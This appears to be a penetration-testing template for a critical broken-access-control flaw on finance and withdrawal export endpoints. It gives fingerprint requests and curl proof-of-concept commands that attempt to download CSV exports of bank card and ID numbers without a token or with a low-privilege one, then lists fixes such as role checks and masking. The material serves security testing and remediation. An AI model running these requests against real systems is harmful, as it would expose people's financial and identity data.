---
title: Finance Export Endpoint Broken Access Control (Bulk Export of Bank Cards + ID Numbers)
cve: None (business logic)
severity: critical
cvss: 9.0
product: In-house finance/withdrawal module (funds)
versions: Any
ports: 80, 443
keywords: finance, export, bank card, ID card, withdrawal, broken access control
entry: /api/finance/export  /api/withdraw/export
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
GET /api/finance/export?startDate=..&endDate=..
GET /api/withdraw/export?status=approved
GET /api/admin/export/member
```

## Prerequisites

- Regular member or low-privilege agent token (sometimes no authentication at all).

## PoC

```bash
# 1) Try unauthenticated first
curl -s 'https://target/api/finance/export?startDate=2026-01-01&endDate=2026-01-31' -o /tmp/e.csv -w '%{http_code} %{size_download}\n'
head -2 /tmp/e.csv
# Verdict: 200 + CSV header containing card number/ID number = hit

# 2) Retry with a regular token (many sites only hide the menu on the frontend)
curl -s 'https://target/api/withdraw/export?status=approved' -H "Authorization: Bearer <t>" -o /tmp/w.csv -w '%{http_code} %{size_download}\n'
head -2 /tmp/w.csv
```

## Exploitation Steps

1. First try without a token (most common);
2. Then try with a low-privilege token; only when both return 403 is it considered secure;
3. After a hit, **take only the header and first 3 rows** as proof of fields (card number/ID number/phone number); do not save the full dataset;
4. Evidence: HTTP headers + CSV header + count (total rows), with content redacted.

## Fix and Mitigation

- Enforce admin role + row-level scope on export endpoints; async jobs + audit logging (who exported how many rows).
- Mask sensitive fields (keep only the last four digits of card numbers), add watermarks to exports.

## References

- OWASP API5 BFLA; personal information protection compliance requirements (minimize exports).
